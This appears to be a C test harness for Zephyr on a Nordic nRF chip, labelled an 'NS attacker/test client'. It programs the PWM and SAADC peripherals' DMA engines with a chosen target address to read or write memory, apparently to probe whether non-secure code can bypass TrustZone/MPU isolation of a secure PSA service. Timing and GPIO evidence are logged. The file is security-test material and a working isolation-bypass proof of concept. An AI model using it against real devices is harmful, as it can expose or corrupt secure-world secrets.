/* NS attacker/test client. Secure MPU service and replay subject are unchanged.
 * PWM is a DMA reader and SAADC is a DMA writer. Peripheral commands execute
 * in real NS CPU context. The secure buffer contains a non-secret test pattern.
 */
#include <zephyr/kernel.h>
#include <hal/nrf_timer.h>
#include <psa/client.h>
#include <stdint.h>

#define REG(a) (*(volatile uint32_t *)(uintptr_t)(a))
#define PWM 0x40021000u
#define ADC 0x4000e000u
#define GPIO 0x40842500u
#define PIN 28u
#define INIT_SID 0xfffff003u
#define FETCH_SID 0xfffff004u

volatile uint16_t td_dma_ns_sequence[4] __attribute__((aligned(4))) = {0x8fa0,0x8123,0x8456,0x8789};
volatile uint32_t td_dma_ns_result = 0xa5a5a5a5u;
volatile struct {
    uint32_t magic, version, selected_case, target_ptr, go, ready, phase, done;
    int32_t init_psa, before_psa, after_psa;
    uint32_t init_sensor, before_sensor, after_sensor, elapsed_ticks;
    uint32_t event_end, amount, ns_result, stopped, initial_level, edge_count;
    uint32_t observed_ticks, edges[24];
} td_dma_evidence;

static uint32_t stamp(void)
{
    nrf_timer_task_trigger(NRF_TIMER1, NRF_TIMER_TASK_CAPTURE0);
    return nrf_timer_cc_get(NRF_TIMER1, 0);
}

static int32_t call(uint32_t sid, volatile uint32_t *status)
{
    uint8_t value=0xa5;
    psa_outvec out={&value,1};
    psa_handle_t handle=psa_connect(sid,1);
    int32_t rc=handle>0 ? psa_call(handle,PSA_IPC_CALL,NULL,0,&out,1) : handle;
    if(handle>0)psa_close(handle);
    *status=value;
    return rc;
}

static void observe_pwm(void)
{
    uint32_t last=(REG(GPIO+0x10)>>PIN)&1;
    td_dma_evidence.initial_level=last;
    uint32_t begin=stamp(), elapsed;
    do {
        uint32_t now=(REG(GPIO+0x10)>>PIN)&1;
        elapsed=stamp()-begin;
        if(now!=last){
            if(td_dma_evidence.edge_count<24)
                td_dma_evidence.edges[td_dma_evidence.edge_count]=elapsed;
            ++td_dma_evidence.edge_count;last=now;
        }
    } while(elapsed<128000u);
    td_dma_evidence.observed_ticks=elapsed;
}

__attribute__((noinline)) void dma_read(uint32_t pointer)
{
    REG(GPIO+0x200+4*PIN)=1;
    REG(GPIO+0xc)=1u<<PIN;
    REG(PWM+0x500)=0;REG(PWM+0x308)=0xffffffffu;
    REG(PWM+0x200)=0;REG(PWM+0x504)=0;REG(PWM+0x508)=16000;
    REG(PWM+0x50c)=0;REG(PWM+0x510)=0;REG(PWM+0x514)=0;
    REG(PWM+0x560)=PIN;
    for(unsigned ch=1;ch<4;++ch)REG(PWM+0x560+4*ch)=0xffffffffu;
    REG(PWM+0x520)=pointer;REG(PWM+0x524)=1;
    REG(PWM+0x528)=0;REG(PWM+0x52c)=0;
    REG(PWM+0x104)=0;REG(PWM+0x110)=0;REG(PWM+0x500)=1;
    td_dma_evidence.phase=30;
    uint32_t begin=stamp();REG(PWM+8)=1;
    observe_pwm();
    td_dma_evidence.elapsed_ticks=stamp()-begin;
    td_dma_evidence.event_end=REG(PWM+0x110);
    REG(PWM+4)=1;begin=stamp();
    while(!REG(PWM+0x104) && stamp()-begin<48000u){}
    td_dma_evidence.stopped=REG(PWM+0x104);
    REG(PWM+0x500)=0;REG(GPIO+0xc)=1u<<PIN;
    td_dma_evidence.phase=40;
}

__attribute__((noinline)) void dma_write(uint32_t pointer)
{
    REG(ADC+0x500)=0;REG(ADC+0x308)=0xffffffffu;
    for(unsigned ch=0;ch<8;++ch){
        REG(ADC+0x510+16*ch)=ch==0 ? 9 : 0;
        REG(ADC+0x514+16*ch)=0;REG(ADC+0x518+16*ch)=0x20000;
    }
    REG(ADC+0x5f0)=2;REG(ADC+0x5f4)=0;
    REG(ADC+0x62c)=pointer;REG(ADC+0x630)=1;
    REG(ADC+0x104)=0;REG(ADC+0x114)=0;REG(ADC+0x500)=1;
    td_dma_evidence.phase=30;
    uint32_t begin=stamp();REG(ADC)=1;REG(ADC+4)=1;
    while(!REG(ADC+0x104) && stamp()-begin<80000u){}
    td_dma_evidence.elapsed_ticks=stamp()-begin;
    td_dma_evidence.event_end=REG(ADC+0x104);
    td_dma_evidence.amount=REG(ADC+0x634);
    td_dma_evidence.ns_result=td_dma_ns_result;
    REG(ADC+8)=1;begin=stamp();
    while(!REG(ADC+0x114) && stamp()-begin<48000u){}
    td_dma_evidence.stopped=REG(ADC+0x114);
    REG(ADC+0x500)=0;
    td_dma_evidence.phase=40;
}

int main(void)
{
    nrf_timer_task_trigger(NRF_TIMER1,NRF_TIMER_TASK_STOP);
    nrf_timer_int_disable(NRF_TIMER1,0xffffffffu);
    nrf_timer_shorts_disable(NRF_TIMER1,0xffffffffu);
    nrf_timer_mode_set(NRF_TIMER1,NRF_TIMER_MODE_TIMER);
    nrf_timer_bit_width_set(NRF_TIMER1,NRF_TIMER_BIT_WIDTH_32);
    nrf_timer_prescaler_set(NRF_TIMER1,0);
    nrf_timer_task_trigger(NRF_TIMER1,NRF_TIMER_TASK_CLEAR);
    nrf_timer_task_trigger(NRF_TIMER1,NRF_TIMER_TASK_START);
    td_dma_evidence.magic=0x5444444d;td_dma_evidence.version=1;
    td_dma_evidence.ready=1;
    while(!td_dma_evidence.go)k_msleep(1);
    td_dma_evidence.phase=1;
    td_dma_evidence.init_psa=call(INIT_SID,&td_dma_evidence.init_sensor);
    td_dma_evidence.before_psa=call(FETCH_SID,&td_dma_evidence.before_sensor);
    td_dma_evidence.phase=2;
    uint32_t selected=td_dma_evidence.selected_case;
    uint32_t pointer=td_dma_evidence.target_ptr;
    if(selected==0)pointer=(uintptr_t)td_dma_ns_sequence;
    if(selected==3)pointer=(uintptr_t)&td_dma_ns_result;
    td_dma_evidence.target_ptr=pointer;
    if(selected<3)dma_read(pointer);
    else if(selected<6)dma_write(pointer);
    td_dma_evidence.after_psa=call(FETCH_SID,&td_dma_evidence.after_sensor);
    td_dma_evidence.phase=50;td_dma_evidence.done=0x434f4d50;
    printk("TD_DMA_END,case=%u,phase=%u\n",selected,td_dma_evidence.phase);
    return 0;
}
